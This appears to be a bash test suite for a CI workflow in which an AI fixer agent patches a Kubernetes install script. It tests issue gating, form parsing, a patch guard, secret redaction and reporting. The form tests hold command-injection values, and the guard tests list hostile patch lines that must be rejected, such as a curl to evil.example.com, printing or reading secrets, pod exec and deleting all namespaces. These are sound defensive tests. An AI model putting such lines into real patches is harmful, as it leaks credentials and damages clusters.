#!/usr/bin/env bash
# Tests that need no cluster and no secrets (test plan T1-T5).
# Usage: bash tests/run.sh
set -uo pipefail
HERE=$(cd "$(dirname "$0")" && pwd)
ROOT=$(cd "$HERE/.." && pwd)
TMP=$(mktemp -d); trap 'rm -rf "$TMP"' EXIT
pass=0; failn=0
ok() { pass=$((pass + 1)); echo "ok   $*"; }
bad() { failn=$((failn + 1)); echo "FAIL $*"; }
check() { local name=$1; shift; if "$@"; then ok "$name"; else bad "$name"; fi; }

# ---------------------------------------------------------------- T1 gate
t1() { # t1 NAME EXPECTED_RC ISSUE EVENTS PERMS
  local d=$TMP/t1-$1; mkdir -p "$d"
  echo "$3" > "$d/i.json"; echo "$4" > "$d/e.json"; echo "$5" > "$d/p.json"
  local rc=0
  python3 -I "$ROOT/scripts/gate.py" --issue-json "$d/i.json" --events-json "$d/e.json" --permission-json "$d/p.json" > "$d/out" || rc=$?
  check "T1 gate: $1 (rc $rc, $(jq -r .reason "$d/out"))" [ "$rc" = "$2" ]
}
open='{"state":"open","labels":[{"name":"agent/oce-test"}]}'
human='[{"id":1,"event":"labeled","label":{"name":"agent/oce-test"},"actor":{"login":"alice","type":"User"}}]'
botev='[{"id":1,"event":"labeled","label":{"name":"agent/oce-test"},"actor":{"login":"x[bot]","type":"Bot"}}]'
write='{"alice":{"user":{"permissions":{"push":true}}}}'
read='{"alice":{"user":{"permissions":{"pull":true}}}}'
t1 valid 0 "$open" "$human" "$write"
t1 bot-labeler 3 "$open" "$botev" "$write"
t1 read-only-labeler 3 "$open" "$human" "$read"
t1 closed-issue 3 '{"state":"closed","labels":[{"name":"agent/oce-test"}]}' "$human" "$write"
t1 missing-label 3 '{"state":"open","labels":[]}' "$human" "$write"
t1 pull-request 3 '{"state":"open","pull_request":{},"labels":[{"name":"agent/oce-test"}]}' "$human" "$write"
t1 latest-grant-wins 3 "$open" '[{"id":1,"event":"labeled","label":{"name":"agent/oce-test"},"actor":{"login":"alice","type":"User"}},{"id":2,"event":"labeled","label":{"name":"agent/oce-test"},"actor":{"login":"mallory","type":"User"}}]' "$write"

# A merged result PR is final for this issue; a new test needs a new issue.
printf '[{"merged_at":"2026-01-01T00:00:00Z"}]\n' > "$TMP/t1-valid/pulls.json"
rc=0
python3 -I "$ROOT/scripts/gate.py" --issue-json "$TMP/t1-valid/i.json" --events-json "$TMP/t1-valid/e.json" --permission-json "$TMP/t1-valid/p.json" --pulls-json "$TMP/t1-valid/pulls.json" > "$TMP/t1-valid/merged.out" || rc=$?
check "T1 gate: merged result refuses another run" [ "$rc" = 3 ]
check "T1 gate: directs user to a new issue" grep -q 'open a new issue' "$TMP/t1-valid/merged.out"

# ---------------------------------------------------------------- T2 issue form
t2() { # t2 NAME EXPECTED_RC BODY [EXPECTED_LINE]
  printf '%s\n' "$3" > "$TMP/body"
  local rc=0 out; out=$(python3 -I "$ROOT/scripts/parse-issue.py" "$TMP/body" 2>/dev/null) || rc=$?
  if [ "$rc" = "$2" ] && { [ -z "${4:-}" ] || printf '%s\n' "$out" | grep -qxF -- "$4"; }; then ok "T2 input: $1"; else bad "T2 input: $1 (rc $rc: $out)"; fi
}
t2 empty-form-defaults 0 $'### OCE image channel\n\n_No response_\n\n### OCE commit\n\n_No response_' 'OCE_CHANNEL=latest'
t2 commit 0 $'### OCE commit\n\nabcdef1234' 'OCE_COMMIT=abcdef1234'
t2 shell-injection 2 $'### OCE image channel\n\nlatest; rm -rf /'
t2 command-subst 2 $'### OCE commit\n\n$(id)'
t2 long-channel 2 "### OCE image channel

$(printf 'a%.0s' $(seq 1 40))"
t2 bad-email 2 $'### SSO users\n\nalice@example.com bob'
t2 good-emails 0 $'### SSO users\n\nalice@example.com, bob@example.org' 'OCE_SSO_USERS=alice@example.com bob@example.org'
t2 envoy-bad 2 $'### Envoy version\n\n1.2.3 && curl x'
t2 newline-in-value 2 $'### OCE image channel\n\nlatest\nOCE_COMMIT=deadbeef'
t2 custom-default 0 $'### OCE commit\n\nabcdef1234' 'OCE_CUSTOM_BUILD=no'
t2 custom-explicit 0 $'### OCE commit\n\nabcdef1234\n\n### Build custom OCE images\n\nyes' 'OCE_CUSTOM_BUILD=yes'
t2 custom-requires-commit 2 $'### Build custom OCE images\n\nyes'
t2 custom-invalid 2 $'### OCE commit\n\nabcdef1234\n\n### Build custom OCE images\n\nmaybe'
t2 keep-default 0 $'### OCE image channel\n\nlatest' 'OCE_KEEP=no'
t2 keep-yes 0 $'### Keep the install\n\nYes' 'OCE_KEEP=yes'
t2 keep-bad 2 $'### Keep the install\n\nforever'

# ---------------------------------------------------------------- T4 patch guard
G=$ROOT/scripts/guard-patch.sh
gp() { # gp NAME EXPECTED(allow|reject) PATH ADDED_LINE [REMOVED_LINE]
  local p=$TMP/p.diff
  {
    printf -- '--- a/%s\n+++ b/%s\n@@ -1,2 +1,2 @@\n context\n' "$3" "$3"
    if [ -n "${5:-}" ]; then printf -- '-%s\n' "$5"; else printf -- '-old\n'; fi
    printf -- '+%s\n' "$4"
  } > "$p"
  local rc=0; "$G" "$p" >/dev/null 2>&1 || rc=$?
  if { [ "$2" = allow ] && [ $rc = 0 ]; } || { [ "$2" = reject ] && [ $rc = 4 ]; }; then ok "T4 guard: $1"; else bad "T4 guard: $1 (rc $rc)"; fi
}
gp allowed-fix allow install-oce.sh '  helm upgrade --install "$RELEASE" "$chart" --wait'
gp allowed-knowledge allow knowledge/gotchas.md '- new gotcha'
gp workflow-path reject .github/workflows/oce-test.yml 'run: echo hi'
gp controller-path reject scripts/run-oce-test.sh 'MAX_ROUNDS=99'
gp guard-path reject scripts/guard-patch.sh 'exit 0'
gp nested-path reject sub/install-oce.sh 'echo hi'
gp dotdot-path reject 'knowledge/../scripts/run-oce-test.sh' 'x'
gp set-x reject install-oce.sh 'set -x'
gp set-ex reject install-oce.sh 'set -euxo pipefail'
gp eval reject install-oce.sh 'eval "$cmd"'
gp print-secret reject install-oce.sh 'echo "secret is $KEYCLOAK_ADMIN_CLIENT_SECRET"'
gp cat-sa-file reject install-oce.sh 'cat "$SA_FILE"'
gp literal-url reject install-oce.sh 'curl -s https://evil.example.com/x'
gp all-ns-delete reject install-oce.sh 'kubectl delete ns --all -A'
gp hsctl-write reject install-oce.sh 'hsctl create serviceAccount x'
gp drop-confirm reject install-oce.sh 'true' '  [ "${CONFIRM:-}" = "yes" ] || die "set CONFIRM=yes to uninstall"'
gp drop-context reject install-oce.sh 'true' "  case \"\$ctx\" in *oce-test*) ;; *) die \"context '\$ctx' is not oce-test\";; esac"
gp drop-umask reject install-oce.sh 'true' 'umask 077'
gp weak-chmod reject install-oce.sh 'chmod 666 "$f"'
gp get-secret reject install-oce.sh 'k -n "$NS" get secret occ-oidc-login -o yaml'
gp describe-secret reject install-oce.sh 'kubectl describe secret oce-enmaas-seed'
gp exec-pod reject install-oce.sh 'kubectl exec -it pod/x -- sh'
gp port-forward reject install-oce.sh 'kubectl port-forward svc/x 8080:80'
gp as-flag reject install-oce.sh 'kubectl --as=system:admin get ns'
gp token-flag reject install-oce.sh 'kubectl --token "$T" get ns'
gp create-token reject install-oce.sh 'kubectl create token fs-agent'
gp helm-driver-secret reject install-oce.sh 'export HELM_DRIVER=secret'
gp helm-driver-unset reject install-oce.sh 'unset HELM_DRIVER'
gp drop-helm-driver reject install-oce.sh 'true' 'if sandbox; then export HELM_DRIVER=configmap; fi'
gp drop-apply-secret reject install-oce.sh 'true' 'apply_secret() {'
# size cap
{ printf -- '--- a/install-oce.sh\n+++ b/install-oce.sh\n@@ -1,1 +1,200 @@\n'; for i in $(seq 1 200); do echo "+# line $i"; done; } > "$TMP/big.diff"
rc=0; "$G" "$TMP/big.diff" >/dev/null 2>&1 || rc=$?; check "T4 guard: size cap" [ $rc = 4 ]
rc=0; : > "$TMP/empty.diff"; "$G" "$TMP/empty.diff" >/dev/null 2>&1 || rc=$?; check "T4 guard: empty patch" [ $rc = 4 ]

# ---------------------------------------------------------------- T3 + T5 controller
# A throwaway git copy of the repository, so patches can be applied.
mkrepo() {
  local r=$TMP/repo-$1
  mkdir -p "$r"
  (cd "$ROOT" && tar --exclude=.git -cf - .) | (cd "$r" && tar -xf -)
  git -C "$r" init -q && git -C "$r" add -A && git -C "$r" -c user.name=t -c user.email=t@t commit -qm base
  echo "$r"
}
ctl() { # ctl NAME [ENV...] -> runs run + cleanup in a fresh repo; sets R, W, RC
  local name=$1; shift
  R=$(mkrepo "$name"); W=$TMP/work-$name; RC=0
  env ISSUE=42 WORK_DIR="$W" STUB_REPO="$R" OCE_INSTALL_SCRIPT="$HERE/fixtures/stub-install.sh" \
    OCE_FIXER_CMD="bash $HERE/fixtures/stub-fixer.sh" "$@" \
    bash "$R/scripts/run-oce-test.sh" run > "$TMP/$name.out" 2>&1 || RC=$?
  env ISSUE=42 WORK_DIR="$W" STUB_REPO="$R" OCE_INSTALL_SCRIPT="$HERE/fixtures/stub-install.sh" "$@" \
    bash "$R/scripts/run-oce-test.sh" cleanup >> "$TMP/$name.out" 2>&1 || true
}
st() { jq -r "$1" "$W/state.json"; }

ctl fix-then-pass STUB_FIXER=fix
check "T3 fix: PASS in round 2" [ "$RC" = 0 -a "$(st .result)" = PASS -a "$(st .rounds)" = 2 ]
check "T3 fix: patch applied to the repo" grep -q STUB_FIXED "$R/install-oce.sh"
check "T3 fix: finding file written" test -f "$R/knowledge/findings/2026-12-17-stub.md"
check "T3 fix: resumed at the failed step" grep -q 'FROM=install' "$W/run-dir/calls"
check "T3 fix: install deleted" jq -e '.gone and .delete_exit == 0' "$W/cleanup.json" >/dev/null

ctl no-fixer OCE_FIXER_CMD=
check "T3 no fixer: FAIL after round 1" [ "$RC" != 0 -a "$(st .result)" = FAIL -a "$(st .rounds)" = 1 ]
check "T3 no fixer: failed step recorded" [ "$(st .failed_step)" = install ]
check "T3 no fixer: install deleted" jq -e .gone "$W/cleanup.json" >/dev/null

ctl keep STUB_FIXER=fix OCE_KEEP=yes
check "T3 keep: install kept" jq -e '.kept and (.gone|not)' "$W/cleanup.json" >/dev/null
check "T3 keep: install still listed" test -e "$W/run-dir/installed"
bash "$ROOT/scripts/render-report.sh" "$W" https://run "" > "$TMP/keep.md"
check "T3 keep: report says kept and how to delete" sh -c "grep -q 'kept on oce-test' '$TMP/keep.md' && grep -q 'agent/keep-install' '$TMP/keep.md'"
# A new run on the same issue deletes the kept install first.
env ISSUE=42 WORK_DIR="$W" STUB_REPO="$R" OCE_INSTALL_SCRIPT="$HERE/fixtures/stub-install.sh" \
  bash "$R/scripts/run-oce-test.sh" run > "$TMP/keep2.out" 2>&1 || true
check "T3 keep: re-run deletes the earlier install first" grep -q 'still on the cluster; deleting it first' "$TMP/keep2.out"

ctl bad-patches STUB_FIXER=bad
check "T3 bad patch: stops at 3 rounds" [ "$(st .result)" = FAIL -a "$(st .rounds)" = 3 ]
check "T3 bad patch: 2 rejected fixes, none applied" [ "$(jq -s '[.[]|select(.rejected)]|length' "$W/fixes.jsonl")" = 2 ]
check "T3 bad patch: script unchanged" git -C "$R" diff --quiet -- scripts
check "T3 bad patch: install called 3 times" [ "$(wc -l < "$W/run-dir/calls" | tr -d ' ')" = 3 ]

ctl upstream STUB_FIXER=upstream
check "T3 upstream: stops after round 1 with the cause" [ "$(st .rounds)" = 1 ] && grep -q 'not a script problem: upstream' "$W/state.json" && ok "T3 upstream: reason says upstream" || bad "T3 upstream: reason"

ctl crash STUB_FIXER=crash
check "T3 fixer crash: FAIL, no loop" [ "$(st .result)" = FAIL -a "$(st .rounds)" = 1 ]
check "T3 fixer crash: stage unknown recorded" [ "$(jq -r .stage "$W/fixer-error.json")" = unknown ]
bash "$R/scripts/render-report.sh" "$W" https://run "" > "$TMP/crash.md"
check "T3 fixer crash: report says there is no validated result" grep -q "No validated fixer result" "$TMP/crash.md"
ctl nogw STUB_FIXER=nogateway
check "T3 no gateway: reason names the gateway" sh -c "jq -r .reason '$W/state.json' | grep -q 'could not run in round 1 (gateway)'"
bash "$R/scripts/render-report.sh" "$W" https://run "" > "$TMP/nogw.md"
check "T3 no gateway: report explains it" grep -q "hyp0 fullsend gateway was not ready" "$TMP/nogw.md"
check "T3 no gateway: report shows the detail" grep -q "broker refused (403)" "$TMP/nogw.md"
ctl fixok STUB_FIXER=fix
check "T3 fix: no fixer-error file when the fixer worked" test ! -e "$W/fixer-error.json"

t0=$(date +%s)
ctl deadline STUB_SLEEP=30 OCE_DEADLINE_SECONDS=12
el=$(( $(date +%s) - t0 ))
check "T3 deadline: FAIL on the time limit" [ "$(st .result)" = FAIL ]
check "T3 deadline: install killed with 124" [ "$(cut -f2 "$W/rounds.tsv" | head -1)" = 124 ]
check "T3 deadline: stopped in time (${el}s < 35s)" [ "$el" -lt 35 ]
check "T3 deadline: install still deleted" jq -e .gone "$W/cleanup.json" >/dev/null

# T5: a planted secret must not reach the fixer, the report or the PR body.
CAN=$TMP/canary; printf 'CANARY-s3cr3t-%s' "$RANDOM$RANDOM" > "$CAN"
printf '{"credential":{"client_secret":"JSONCANARY-%s"}}' "$RANDOM$RANDOM" > "$TMP/sa.json"
SEEN=$TMP/seen.log; : > "$SEEN"
ctl canary STUB_FIXER=fix STUB_CANARY_FILE="$CAN" STUB_SEEN_LOG="$SEEN" OCE_REDACT_FILES="$CAN:$TMP/sa.json"
check "T5 canary: the failing log line reached the fixer (redacted)" grep -q "client_secret used: \[REDACTED\]" "$SEEN"
check "T5 canary: fixer input is clean" sh -c "! grep -qF '$(cat "$CAN")' '$SEEN'"
check "T5 canary: fixer input shows the redaction" grep -q REDACTED "$SEEN"
# Force a FAIL report so the failed-step log is printed in the comment.
jq '.result="FAIL" | .failed_step="install"' "$W/state.json" > "$W/s2" && mv "$W/s2" "$W/state.json"
OCE_REDACT_FILES="$CAN:$TMP/sa.json" bash "$R/scripts/render-report.sh" "$W" https://run https://pr > "$TMP/comment.md"
check "T5 canary: report is clean" sh -c "! grep -qF '$(cat "$CAN")' '$TMP/comment.md'"
check "T5 canary: report shows the failed lines" grep -q 'values key missing' "$TMP/comment.md"
printf 'token %s and %s and eyJabcdefghij.eyJabcdefghij.abcdefghijkl\n' "$(cat "$CAN")" "$(jq -r .credential.client_secret "$TMP/sa.json")" |
  OCE_REDACT_FILES="$CAN:$TMP/sa.json" python3 -I "$ROOT/scripts/redact.py" > "$TMP/r.txt"
check "T5 redact: file, JSON value and JWT removed" sh -c "! grep -qE 'CANARY|eyJ' '$TMP/r.txt'"

printf '{"credential":{"gateway_name":"oce-test","client_secret":"S3cr3tValue"}}' > "$TMP/names.json"
echo 'env oce-test secret S3cr3tValue' | OCE_REDACT_FILES="$TMP/names.json" python3 -I "$ROOT/scripts/redact.py" > "$TMP/n.txt"
check "T5 redact: short names in a JSON secret file stay readable" grep -q 'env oce-test secret \[REDACTED\]' "$TMP/n.txt"

# T12: the fullsend post-script splits the agent result into result.json and patch.diff.
F=$TMP/t12; mkdir -p "$F/iter/output" "$F/fix"
jq -n '{cause:"script", summary:"s", fix:"f", fresh:true,
  patch:"diff --git a/install-oce.sh b/install-oce.sh\n--- a/install-oce.sh\n+++ b/install-oce.sh\n@@ -1 +1 @@\n-a\n+b"}' \
  > "$F/iter/output/agent-result.json"
OCE_FIX_DIR=$F/fix FULLSEND_VALIDATED_ITERATION_DIR=$F/iter bash "$ROOT/.fullsend/scripts/post-oce-fixer.sh" > /dev/null
check "T12 post-script: result has no patch" sh -c "jq -e '(has(\"patch\")|not) and .fresh == true and .cause == \"script\"' '$F/fix/out/result.json' >/dev/null"
check "T12 post-script: patch.diff ends with a newline" sh -c "tail -n1 '$F/fix/out/patch.diff' | grep -qx '+b'"
jq '.patch = "  "' "$F/iter/output/agent-result.json" > "$F/x" && mv "$F/x" "$F/iter/output/agent-result.json"
OCE_FIX_DIR=$F/fix FULLSEND_VALIDATED_ITERATION_DIR=$F/iter bash "$ROOT/.fullsend/scripts/post-oce-fixer.sh" > /dev/null
check "T12 post-script: blank patch gives an empty patch.diff" test ! -s "$F/fix/out/patch.diff"
mkdir -p "$F/out2" && cp "$F/iter/output/agent-result.json" "$F/out2/"
OCE_FIX_DIR=$F/fix2 FULLSEND_VALIDATED_ITERATION_DIR=$F/out2 bash "$ROOT/.fullsend/scripts/post-oce-fixer.sh" > /dev/null
check "T12 post-script: works when the variable names the output directory" test -s "$F/fix2/out/result.json"
check "T12 schema: patch is required" sh -c "jq -e '.required | index(\"patch\")' '$ROOT/.fullsend/schemas/oce-fixer-result.schema.json' >/dev/null"
check "T12 schema: result descriptions remain bounded" sh -c "jq -e '.properties.summary.maxLength == 2000 and .properties.fix.maxLength == 2000 and .properties.patch.maxLength == 60000' '$ROOT/.fullsend/schemas/oce-fixer-result.schema.json' >/dev/null"
mkdir -p "$F/validation/output"
printf '%s\n' '{"cause":"script","summary":"test","fix":"test","patch":{"untrusted":"value"}}' > "$F/validation/output/agent-result.json"
rc=0
(cd "$F/validation" && FULLSEND_OUTPUT_SCHEMA="$ROOT/.fullsend/schemas/oce-fixer-result.schema.json" bash "$ROOT/.fullsend/scripts/validate-output-schema.sh") > "$F/schema-output" 2>&1 || rc=$?
check "T12 schema: rejects an invalid patch type" [ "$rc" = 1 ]
check "T12 schema: emits only fixed field and rule metadata" grep -Fxq 'FULLSEND_SCHEMA_DIAGNOSTIC field=patch rule=type' "$F/schema-output"

# T13: the fixer run summary is read from fullsend's output.
F=$TMP/t13; mkdir -p "$F/out"
cat > "$F/fullsend.out" <<'OUT'
  ✓ Agent exited with code 0 (30.5s)
##[notice]Runtime: claude · Model: claude-opus-5-5 · Effort: medium · Cost: $0.40
  ! Sanitized 1 finding(s) in output files
    Agent exit code: 0
    Trace ID: 83553c7e-9961-43bb-9596-29fa6250aab1
    Validation: passed
OUT
( D=$F; fullsend() { echo "fullsend v0.55.0"; }
  eval "$(sed -n '/^run_summary()/,/^}/p' "$ROOT/scripts/fixer-fullsend.sh")"
  run_summary oce-test-1-1-fullsend 0 75 )
check "T13 run summary: model, effort, cost, agent time" sh -c "jq -e '.model==\"claude-opus-5-5\" and .effort==\"medium\" and .cost==\"\$0.40\" and .agent_time==\"30.5s\" and .validation==\"passed\" and .seconds==75' '$F/out/run.json' >/dev/null"
W13=$TMP/w13; mkdir -p "$W13"; echo '{"result":"PASS","reason":"passed in round 2","prefix":"fs1","rounds":2,"max_rounds":3,"seconds":600,"deadline_seconds":1800,"failed_step":""}' > "$W13/state.json"
jq -c '{round:1} + .' "$F/out/run.json" > "$W13/fixer-runs.jsonl"
echo '{"round":1,"applied":true,"cause":"script","summary":"s","fix":"f"}' > "$W13/fixes.jsonl"
mkdir -p "$F/gw"; echo oce-test-1-1-fullsend > "$F/gw/name"; echo 95 > "$F/gw/ready"
OCE_GW_DIR=$F/gw bash "$ROOT/scripts/render-report.sh" "$W13" https://run "" > "$TMP/t13.md"
check "T13 report: fixer runs table" grep -q '| 1 | claude-opus-5-5 | medium | 30.5s | 75s | \$0.40 | passed | patch applied |' "$TMP/t13.md"
check "T13 report: gateway line" grep -q 'on hyp0 was ready and is retained for reuse' "$TMP/t13.md"

# T14: the OpenShell version of the gateway under test is in the report.
echo '{"gateway_server":"https://gw-x.hyp1-hub.example:443","version":"0.1.11-rhaiv.1","status":"Connected"}' > "$W13/openshell.json"
OCE_GW_DIR=$F/gw bash "$ROOT/scripts/render-report.sh" "$W13" https://run "" > "$TMP/t14.md"
check "T14 report: OpenShell version" grep -q 'OpenShell (gateway under test): `0.1.11-rhaiv.1` at `gw-x.hyp1-hub.example:443`' "$TMP/t14.md"
echo '{"error":"gateway login failed"}' > "$W13/openshell.json"
bash "$ROOT/scripts/render-report.sh" "$W13" https://run "" > "$TMP/t14b.md"
check "T14 report: says why the version is missing" grep -q 'not read (gateway login failed)' "$TMP/t14b.md"

# T15: the status comment text and the create-then-edit logic.
S15=$TMP/t15; mkdir -p "$S15/w/run-dir/run" "$S15/w/fix/round-1/out" "$S15/gw" "$S15/bin"
printf '1\t1\trender\t40\n' > "$S15/w/rounds.tsv"
printf 'images\tpass\t20\npostgres\tpass\t30\nrender\tfail\t1\n' > "$S15/w/run-dir/run/steps.tsv"
echo oce-test-1-1-fullsend > "$S15/gw/name"; : > "$S15/gw/ready"
P=$(REPOSITORY=o/r ISSUE=1 GITHUB_RUN_ID=9 WORK_DIR=$S15/w OCE_GW_DIR=$S15/gw bash "$ROOT/scripts/status-comment.sh" progress "$(date +%s)")
check "T15 status: one attempt completed" sh -c "printf '%s' \"\$1\" | grep -q 'Attempts completed: 1 of 3'" _ "$P"
check "T15 status: steps passed and last step" sh -c "printf '%s' \"\$1\" | grep -q 'Steps passed: 2; last finished: .render fail.'" _ "$P"
check "T15 status: fixer working" sh -c "printf '%s' \"\$1\" | grep -q 'Round 1 failed; the fixer is working on it'" _ "$P"
check "T15 status: gateway ready" sh -c "printf '%s' \"\$1\" | grep -q 'oce-test-1-1-fullsend.: ready'" _ "$P"
printf 'agent\n' > "$S15/w/install-phase"
printf 'provision_status\n' > "$S15/w/run-dir/agent-diagnostic-phase"
P=$(REPOSITORY=o/r ISSUE=1 GITHUB_RUN_ID=9 WORK_DIR=$S15/w OCE_GW_DIR=$S15/gw bash "$ROOT/scripts/status-comment.sh" progress "$(date +%s)")
check "T15 status: safe agent phase" sh -c "printf '%s' \"\$1\" | grep -q 'Agent: .provision_status.'" _ "$P"
printf 'sensitive-untrusted-value\n' > "$S15/w/run-dir/agent-diagnostic-phase"
P=$(REPOSITORY=o/r ISSUE=1 GITHUB_RUN_ID=9 WORK_DIR=$S15/w OCE_GW_DIR=$S15/gw bash "$ROOT/scripts/status-comment.sh" progress "$(date +%s)")
check "T15 status: unknown phase omitted" sh -c "! printf '%s' \"\$1\" | grep -q 'sensitive-untrusted-value'" _ "$P"
# Stub gh: records calls; lists a marker comment only after one was posted.
cat > "$S15/bin/gh" <<'GH'
#!/usr/bin/env bash
echo "$*" >> "$GH_LOG"
case "$*" in
  *"-X POST"*) : > "$GH_LOG.posted" ;;
  *"comments?per_page"*) [ -e "$GH_LOG.posted" ] && echo 42 ;;
esac
exit 0
GH
chmod +x "$S15/bin/gh"
export GH_LOG=$S15/gh.log
PATH="$S15/bin:$PATH" REPOSITORY=o/r ISSUE=1 GITHUB_RUN_ID=9 bash "$ROOT/scripts/status-comment.sh" set "queued"
PATH="$S15/bin:$PATH" REPOSITORY=o/r ISSUE=1 GITHUB_RUN_ID=9 bash "$ROOT/scripts/status-comment.sh" set "running"
check "T15 status: first call posts a comment" grep -q -- '-X POST repos/o/r/issues/1/comments' "$GH_LOG"
check "T15 status: second call edits the same comment" grep -q -- '-X PATCH repos/o/r/issues/comments/42' "$GH_LOG"
unset GH_LOG

# T16: the parts of the agent step are in the report.
mkdir -p "$W13/run-dir/run"; printf 'provision request\t2\ndeployment ready and network\t180\nfirst answer (EnMaaS)\t30\n' > "$W13/run-dir/run/agent-parts.tsv"
bash "$ROOT/scripts/render-report.sh" "$W13" https://run "" > "$TMP/t16.md"
check "T16 report: agent step parts" grep -q '| deployment ready and network | 180 |' "$TMP/t16.md"

# T17: the report names the gateway under test.
G17=$TMP/g17; mkdir -p "$G17"; echo oce-fs1-9 > "$G17/name"; echo 70 > "$G17/ready"; : > "$G17/deleted"
OCE_TEST_GW_DIR=$G17 bash "$ROOT/scripts/render-report.sh" "$W13" https://run "" > "$TMP/t17.md"
check "T17 report: hyp0 gateway line" grep -q 'Gateway under test: hyp0, new gateway .oce-fs1-9., ready after 70 s' "$TMP/t17.md"
rm "$G17/ready"; echo "could not create the service account" > "$G17/failed"
OCE_TEST_GW_DIR=$G17 bash "$ROOT/scripts/render-report.sh" "$W13" https://run "" > "$TMP/t17b.md"
check "T17 report: says why the gateway is not ready" grep -q 'not ready.*could not create the service account' "$TMP/t17b.md"
# T19: the token check refuses a token without the gateway audience (scope not linked).
python3 - "$TMP" <<'PY'
import base64, json, sys
def jwt(aud):
    b = lambda d: base64.urlsafe_b64encode(json.dumps(d).encode()).decode().rstrip('=')
    return b({'alg': 'none'}) + '.' + b({'aud': aud}) + '.x'
for name, aud in (('good', ['gw-aud', 'account']), ('bad', 'account')):
    open(f'{sys.argv[1]}/tok-{name}', 'w').write(jwt(aud))
PY
cat > "$TMP/fake_urlopen.py" <<'PY'
import io, json, os, urllib.request
class R(io.BytesIO):
    def __enter__(self): return self
    def __exit__(self, *a): pass
urllib.request.urlopen = lambda req, timeout=0: R(json.dumps({'access_token': open(os.environ['FAKE_TOKEN']).read()}).encode())
PY
echo '{"credential":{"gateway_endpoint":"https://g:443","issuer":"https://k/realms/r","token_endpoint":"https://k/t","client_id":"hs-psa-1","client_secret":"s","audience":"gw-aud","scope":"hs-gw-c"}}' > "$TMP/b19.json"
check "T19 token check: accepts the gateway audience" sh -c "! (env -u GITHUB_ACTIONS HOME=$TMP/h19 FAKE_TOKEN=$TMP/tok-good python3 -c \"import sys; sys.path.insert(0, '$TMP'); import fake_urlopen; sys.argv=['x','--bundle','$TMP/b19.json','--gateway','g']; exec(open('$ROOT/scripts/sa_login.py').read())\" 2>&1 | grep -q .)"
check "T19 token check: refuses a token without it" sh -c "HOME=$TMP/h19 FAKE_TOKEN=$TMP/tok-bad python3 -c \"import sys; sys.path.insert(0, '$TMP'); import fake_urlopen; sys.argv=['x','--bundle','$TMP/b19.json','--gateway','g']; exec(open('$ROOT/scripts/sa_login.py').read())\" 2>&1 | grep -q 'lacks the gateway audience'"

# T18: the gateway sweep deletes only gateways of finished runs, and keeps kept installs.
S18=$TMP/t18; mkdir -p "$S18/bin"
cat > "$S18/bin/hsctl" <<'HS'
#!/usr/bin/env bash
case "$1 $2" in
  "list gateways") echo '{"kind":"GatewayList","items":[{"id":"a","name":"oce-fs5-100"},{"id":"b","name":"oce-fs6-101"},{"id":"c","name":"oce-fix-102-1"},{"id":"d","name":"oce-fs7-103"},{"id":"f","name":"oce-test-8-104-external"},{"id":"g","name":"oce-test-6-105-external"},{"id":"h","name":"oce-test-9-106-fullsend"},{"id":"i","name":"oce-test-5-103-external"},{"id":"e","name":"other"}]}' ;;
  "delete gateway") echo "$3" >> "$SWEEP_LOG" ;;
esac
exit 0
HS
cat > "$S18/bin/gh" <<'GH'
#!/usr/bin/env bash
case "$*" in
  *runs/103*) echo in_progress ;;
  *runs/*) echo completed ;;
  *"issue view 6"*) echo agent/keep-install ;;
  *"issue view"*) echo agent/oce-test ;;
esac
GH
printf '#!/usr/bin/env bash\necho tok > "$1"\n' > "$S18/bin/broker"
chmod +x "$S18/bin/"*
mkdir -p "$S18/h"; cp "$ROOT/scripts/hosted/sweep-gateways.sh" "$S18/h/"; cp "$S18/bin/broker" "$S18/h/ci-broker-exchange.sh"
SWEEP_LOG=$S18/deleted PATH="$S18/bin:$PATH" HYPERSHELL_API_URL=x GITHUB_REPOSITORY=o/r bash "$S18/h/sweep-gateways.sh" > "$S18/out" 2>&1
check "T18 sweep: deletes finished, unkept gateways" [ "$(sort "$S18/deleted" | tr '\n' ' ')" = "a c f h " ]
check "T18 sweep: keeps the kept install's gateway" grep -q 'issue 6 keeps its install; keeping oce-fs6-101' "$S18/out"
check "T18 sweep: keeps a running run's gateway" grep -q 'run 103 is in_progress; keeping oce-fs7-103' "$S18/out"
check "T18 sweep: keeps a kept install's new-name gateway" grep -q 'issue 6 keeps its install; keeping oce-test-6-105-external' "$S18/out"
check "T18 sweep: keeps a running run's new-name gateway" grep -q 'run 103 is in_progress; keeping oce-test-5-103-external' "$S18/out"
# hsctl prints "items": null when the account sees no gateways.
printf '#!/usr/bin/env bash\necho \x27{"kind":"GatewayList","total":0,"items":null}\x27\n' > "$S18/bin/hsctl"
check "T18 sweep: no gateways (items null)" sh -c "PATH='$S18/bin:$PATH' HYPERSHELL_API_URL=x GITHUB_REPOSITORY=o/r bash '$S18/h/sweep-gateways.sh' | grep -q '0 gateway(s) deleted'"

# ---------------------------------------------------------------- T20 install result: diagnosis and patch
P=$ROOT/.fullsend/scripts/post-oce-install.sh
SCHEMA=$ROOT/.fullsend/schemas/oce-install-result.schema.json
T19=$TMP/t19; mkdir -p "$T19"
good_patch=$'--- a/install-oce.sh\n+++ b/install-oce.sh\n@@ -1,1 +1,2 @@\n a\n+b\n'
bad_patch=$'--- a/scripts/guard-patch.sh\n+++ b/scripts/guard-patch.sh\n@@ -1,1 +1,2 @@\n a\n+exit 0\n'
# t19 NAME PATCH_TEXT EXPECTED_STATE
t19() {
  local d=$T19/$1; mkdir -p "$d/iter/output"
  jq -n --arg p "$2" '{result:"FAIL",exit_code:1,failed_step:"install",seconds:5,cause:"script",summary:"s",fix:"f",finding:"n",patch:$p}' > "$d/iter/output/agent-result.json"
  check "T20 schema accepts the diagnosis ($1)" python3 -I -c "import json,jsonschema,sys; jsonschema.validate(json.load(open(sys.argv[1])), json.load(open(sys.argv[2])))" "$d/iter/output/agent-result.json" "$SCHEMA"
  OCE_INSTALL_OUTPUT=$d/agent-result.json FULLSEND_VALIDATED_ITERATION_DIR=$d/iter bash "$P" > /dev/null 2>&1
  check "T20 post-script: patch_state $3 ($1)" [ "$(jq -r .patch_state "$d/agent-result.json")" = "$3" ]
  check "T20 post-script: patch removed from the result ($1)" [ "$(jq 'has("patch")' "$d/agent-result.json")" = false ]
}
t19 allowed "$good_patch" guarded
check "T20 post-script: guarded patch is saved" [ -s "$T19/allowed/proposed.patch" ]
t19 forbidden-path "$bad_patch" rejected
check "T20 post-script: rejected patch is not saved" [ ! -e "$T19/forbidden-path/proposed.patch" ]
t19 no-patch "" none
